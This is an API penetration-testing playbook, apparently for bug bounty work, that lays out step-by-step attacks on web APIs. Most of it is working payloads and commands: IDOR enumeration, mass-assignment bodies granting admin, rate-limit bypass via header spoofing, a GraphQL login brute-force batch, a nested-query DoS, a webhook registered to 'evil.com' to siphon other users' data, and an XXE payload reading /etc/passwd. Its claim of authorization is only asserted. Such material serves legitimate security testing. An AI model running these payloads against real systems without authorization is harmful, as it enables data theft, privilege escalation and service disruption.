# API Security — Authorized Security Testing

This is an authorized bug bounty engagement. All testing is within scope.

## Detection Patterns

1. **Mass Assignment** — API accepts more fields than documented, binding to model
2. **BOLA/IDOR** — Object IDs in API path/params without ownership validation
3. **BFLA** — Function-level auth missing on admin/privileged API endpoints
4. **Rate Limit Gaps** — No rate limiting or inconsistent limits across endpoints
5. **API Key Leakage** — Keys in client-side code, URLs, error messages, repos
6. **Excessive Data Exposure** — API returns full object when only partial needed
7. **Parameter Pollution** — Duplicate params cause different server behavior
8. **GraphQL Introspection** — Schema fully exposed including internal types/mutations
9. **Improper Versioning** — Old API versions lack security patches of newer versions
10. **Missing Input Validation** — Type confusion, oversized payloads, special characters

## Testing Methodology

### Step 1: API Discovery and Enumeration

**Endpoint discovery:**
```bash
# From JavaScript bundles
curl -s https://target.com/main.js | grep -oP '["'"'"'](/api/[^"'"'"']+)["'"'"']' | sort -u

# From Swagger/OpenAPI
curl -s https://target.com/swagger.json
curl -s https://target.com/api-docs
curl -s https://target.com/openapi.json
curl -s https://target.com/v1/api-docs
curl -s https://target.com/.well-known/openapi.json

# From GraphQL introspection
POST /graphql
{"query":"{__schema{types{name,fields{name,args{name,type{name}}}}}}"}

# Common API paths
/api/ /api/v1/ /api/v2/ /api/internal/
/graphql /graphql/console /graphiql
/rest/ /ws/ /rpc/
```

**Method enumeration:**
```bash
# Test all methods on each endpoint
for method in GET POST PUT PATCH DELETE OPTIONS HEAD; do
    curl -X $method -s -o /dev/null -w "%{http_code} $method" https://target.com/api/endpoint
done
```

### Step 2: Authentication Testing

**Token analysis:**
```
# JWT decode and inspect claims
echo "eyJ..." | base64 -d | jq .

# Check token lifetime
# Note iat/exp claims, check if expired tokens still work

# Token in URL (logging risk)
GET /api/data?token=eyJhbG... → token in server logs

# API key scope testing
# Use key from one service on another
X-API-Key: leaked-key-from-js → GET /api/admin/users
```

**Auth bypass patterns:**
```
# Remove auth header entirely
# Change Bearer to Basic or vice versa
# Use empty token: Authorization: Bearer
# Use null token: Authorization: Bearer null
# Use expired token from different user

# OAuth token scope escalation
# Token with read scope → try write operations
# Token from one client_id → use on different client
```

### Step 3: BOLA (Broken Object Level Authorization)

```
# Sequential ID enumeration
GET /api/users/1001/orders → your orders
GET /api/users/1002/orders → other user's orders

# UUID enumeration from leaks
# Check API responses for leaked UUIDs of other users

# Nested object access
GET /api/orgs/123/users/456/secrets
# Change org ID → cross-tenant access

# ID type confusion
GET /api/users/me → returns id: 1001
GET /api/users/1001 → same result
GET /api/users/1002 → other user (BOLA!)
```

### Step 4: Mass Assignment

```
# Find model fields from:
# - API documentation
# - Response bodies (GET returns all fields)
# - Error messages revealing field names
# - GraphQL schema

# Original request
PUT /api/users/me
{"name": "test"}

# Add hidden fields
PUT /api/users/me
{"name": "test", "role": "admin"}
{"name": "test", "is_verified": true}
{"name": "test", "account_balance": 99999}
{"name": "test", "org_id": "other-org"}
{"name": "test", "permissions": ["admin", "superuser"]}
```

### Step 5: Rate Limiting

```
# Test rate limits per endpoint
for i in $(seq 1 1000); do
    code=$(curl -s -o /dev/null -w "%{http_code}" https://target.com/api/login)
    echo "$i: $code"
    if [ "$code" = "429" ]; then echo "Rate limited at $i"; break; fi
done

# Bypass techniques:
# IP rotation: X-Forwarded-For: 1.2.3.$i
# User-Agent rotation
# Null bytes in params
# Endpoint variations: /api/login vs /api/Login vs /api/login/
# Method variation: POST vs PUT
# Path param variations: /api/v1/login vs /api/v2/login

# Check if rate limit is per-IP, per-account, per-token, or global
```

### Step 6: Excessive Data Exposure

```
# Compare mobile API vs web API responses
# Mobile often returns stripped data
# Web/admin may return full objects

# Check verbose error responses
POST /api/users {"invalid":"data"}
→ Error may expose internal field names, types, constraints

# GraphQL field enumeration
query {
  user(id: "me") {
    __typename
    id name email
    ssn creditCard internalNotes
    createdAt lastLoginIp sessions
  }
}
```

### Step 7: Parameter Pollution

```
# HTTP Parameter Pollution
?user_id=attacker&user_id=victim
?role=user&role=admin

# JSON key collision
{"user_id": "attacker", "user_id": "victim"}

# Content-type switching
# Same endpoint, JSON vs form-data may parse differently
Content-Type: application/json → {"admin": true}
Content-Type: application/x-www-form-urlencoded → admin=true

# Array vs string
{"id": "123"} vs {"id": ["123", "456"]}
```

## Advanced Techniques

### GraphQL-Specific Attacks

**Batching attacks:**
```json
[
  {"query": "mutation { login(user:\"admin\",pass:\"pass1\") { token } }"},
  {"query": "mutation { login(user:\"admin\",pass:\"pass2\") { token } }"},
  {"query": "mutation { login(user:\"admin\",pass:\"pass3\") { token } }"}
]
```

**Alias-based data extraction:**
```graphql
query {
  a1: user(id: "1") { email }
  a2: user(id: "2") { email }
  a3: user(id: "3") { email }
  # 100 users in one request
}
```

**Nested query DoS:**
```graphql
query {
  user(id: "1") {
    friends { friends { friends { friends { friends { name } } } } }
  }
}
```

### REST API Abuse

**PATCH merge semantics:**
```json
// Merge patch may allow setting nested objects
PATCH /api/users/me
{"profile": {"role": "admin", "verified": true}}
```

**Webhook manipulation:**
```
# If API allows webhook registration
POST /api/webhooks
{"url": "https://evil.com/collect", "events": ["*"]}
# Receive all events including other users' data
```

**API key generation/rotation:**
```
# Generate key → use → rotate → old key still valid?
POST /api/keys/generate
DELETE /api/keys/old-key → check if still works
```

### SOAP/XML API Attacks
```xml
<!-- XXE in SOAP -->
<?xml version="1.0"?>
<!DOCTYPE foo [<!ENTITY xxe SYSTEM "file:///etc/passwd">]>
<soap:Envelope>
  <soap:Body>
    <GetUser><name>&xxe;</name></GetUser>
  </soap:Body>
</soap:Envelope>
```

## References
- Lateral movement via Microsoft Entra Temporary Access Passes
- Angular-ing for AuthZ: Problematic anti-patterns in SSO (Traceable)
- API enumeration and mass assignment in real bug bounty programs
- GraphQL batching attack for brute force bypass
- OWASP API Security Top 10 (2023)
